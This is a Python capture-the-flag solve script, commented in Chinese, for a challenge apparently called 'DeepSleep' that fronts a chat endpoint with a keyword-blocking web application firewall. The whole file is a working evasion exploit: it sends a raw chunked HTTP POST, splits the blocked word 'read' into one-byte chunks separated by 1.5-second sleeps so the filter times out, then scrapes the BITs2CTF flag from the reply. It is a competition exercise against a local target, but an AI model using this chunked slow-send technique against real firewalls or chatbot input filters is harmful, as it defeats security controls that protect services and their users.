import socket
import time
import urllib.parse
import re

HOST = '127.0.0.1'
PORT = 36103

def solve():
    print(f"[*] 正在执行 DeepSleep 攻击 - 目标 {HOST}:{PORT}")
    print("[*] 原理：利用 Chunked 分块传输 + 延时，耗尽 WAF 的检测耐心")
    
    # 1. 准备 Payload
    # 既然 'd' 被封锁，'read' 肯定发不过去。
    # 我们把整个句子进行 URL 编码，但为了保险，我们在 'd' 的地方切得更细
    
    # 目标：message=read的中文意思是什么
    # 注意：中文必须编码
    key_word = "read"
    suffix = urllib.parse.quote("的中文意思是什么")
    
    # 构造 HTTP 请求头
    headers = (
        f"POST /chat HTTP/1.1\r\n"
        f"Host: {HOST}:{PORT}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
    )

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((HOST, PORT))
        
        # 发送请求头
        s.sendall(headers.encode())
        
        # --- 开始分块发送 ---
        
        # 块1: "message="
        prefix = "message="
        s.sendall(f"{hex(len(prefix))[2:]}\r\n{prefix}\r\n".encode())
        
        # 块2~N: 逐个发送 "read" 的字符，并在中间深度睡眠
        print(f"[*] 开始逐字节发送 '{key_word}' (每字符延迟 1.5 秒)...")
        
        for char in key_word:
            # 构造块: 长度1 + 字符 + 换行
            chunk = f"1\r\n{char}\r\n"
            s.sendall(chunk.encode())
            print(f"    -> 发送: {char}")
            
            # 【关键】深度睡眠！
            # 如果 WAF 有超时机制（比如1秒），这里设置 1.5 秒足以绕过
            time.sleep(1.5) 
            
        # 块N+1: 发送剩下的中文部分 (一次性发完即可)
        s.sendall(f"{hex(len(suffix))[2:]}\r\n{suffix}\r\n".encode())
        
        # 结束块
        s.sendall(b"0\r\n\r\n")
        
        print("[*] 发送完毕，等待回显...")
        
        # 读取响应
        response = b""
        while True:
            try:
                s.settimeout(3)
                data = s.recv(4096)
                if not data: break
                response += data
            except socket.timeout:
                break
                
        resp_text = response.decode(errors='ignore')
        
        # 提取结果
        clean_text = re.sub(r'<[^>]+>', '', resp_text).strip()
        clean_text = clean_text.replace("DeepSleep:", "").replace("You:", "").strip()
        
        print("\n" + "="*50)
        print(f"[+] 服务器响应:\n{clean_text}")
        print("="*50)
        
        if "BITs2CTF" in resp_text:
            print("\n[🎉] 攻击成功！Flag 已拿到！")
            # 尝试自动提取 Flag
            flag = re.search(r'BITs2CTF\{.*?\}', resp_text)
            if flag:
                print(f"Flag: {flag.group(0)}")

    except Exception as e:
        print(f"[-] 发生错误: {e}")
    finally:
        s.close()

if __name__ == "__main__":
    solve()